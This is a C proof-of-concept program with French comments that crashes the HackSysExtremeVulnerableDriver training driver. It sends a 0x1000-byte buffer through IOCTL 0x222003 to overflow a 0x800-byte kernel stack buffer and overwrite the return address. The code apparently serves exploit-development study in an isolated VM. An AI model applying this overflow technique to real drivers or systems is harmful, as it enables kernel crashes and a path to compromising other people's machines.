/ ________________________________PoC de crash HEVD (Stack Buffer Overflow)_________________________________________________

//            L'idee est de provoquer un dépassement de buffer dans TriggerBufferOverflowStack
//                          en envoyant 0x1000 octets (capacité du driver = 0x800).
//
//   la vulnerabilite est que grace a Guidra : param_2 ( c'est la taille du buffer) n'est pas comparé à 0x800 avant
//   le memcpy(type qui sert pour la copie), l'erreur ici est que le binaire peux accepter n'aimporte quoi ceci provoquera un kernel crash 
//   

//  __________________________A tester sur VM Windows isolée, HEVD chargé, console admin________________________________________


#include <windows.h>
#include <stdio.h>
#include <string.h>

//_______________Code IOCTL correspondant à TriggerBufferOverflowStack dans HEVD________________________________________________


#define IOCTL_HEVD_BUFFER_OVERFLOW_STACK 0x222003 // changeable en fonction de la Fonction concerne

int main(void)
{
    HANDLE hDevice;           // handle vers le device HEVD
    
    DWORD  err = 0;   // code d'erreur des API Windows
          
    DWORD  bytesReturned = 0;   // octets retournés par le driver (non utilisé ici)    

    BOOL ok;  //  booléen (ducoup false or true) qui sont evidement signe pour windows 

    
    char buffer[0x1000]; // declaration  de 0x1000 octet alors que la capaciter est a 0x800 = DANGER

    memset(buffer, 'B', sizeof(buffer));   // remplit le buffer avec 'B' (0x42)

    // ____________________________Ouverture du device HEVD ______________________________
    
    hDevice = CreateFileA(
        "\\\\.\\HackSysExtremeVulnerableDriver",   // nom du device (symlink)
        GENERIC_READ | GENERIC_WRITE,              // lecture + écriture
        0,                                          // pas de partage
        NULL,                                       // sécurité par défaut
        OPEN_EXISTING,                              // ouvre un objet existant
        FILE_ATTRIBUTE_NORMAL,                      // attributs normaux
        NULL                                        // pas de template
    );

    if (hDevice == INVALID_HANDLE_VALUE) {
        err = GetLastError();
        printf("CreateFile a échoué: %lu (0x%lX)\n", err, err);
        return 1;   
    }

    printf("HEVD ouvert. Handle = %p\n", (void*)hDevice);
    printf("Envoi de 0x1000 octets (0x800 de dépassement)...\n");

    // ___________________envoi de  la  requete vers le driver ____________________________


    // DeviceIoControl envoie le buffer au driver via l'IOCTL 0x222003.
    // Le driver copie 0x1000 octets dans un buffer local de 0x800.
    // Les 0x800 octets excédentaires écrasent l'adresse de retour
    // et c'est la que l'ecran bleu de la machien apparet


    ok = DeviceIoControl(
        hDevice,
        IOCTL_HEVD_BUFFER_OVERFLOW_STACK,   // code IOCTL
        buffer,                              // buffer d'entrée
        (DWORD)sizeof(buffer),               // taille d'entrée = 0x1000
        NULL,                                // pas de buffer de sortie
        0,                                   // taille de sortie = 0
        &bytesReturned,                      // octets retournés
        NULL                                 // pas d'overlapped
    );

    if (!ok) {
        err = GetLastError();
        printf("DeviceIoControl a échoué: %lu (0x%lX)\n", err, err);
        CloseHandle(hDevice);
        return 1;
    }

    printf("IOCTL envoyé. Octets retournés = %lu\n", bytesReturned);  // Si on arrive ici, le driver n'a pas crashé (ne devrait pas arriver avec 0x1000)

    CloseHandle(hDevice);
    return 0;  //// fermeture du Device 
}
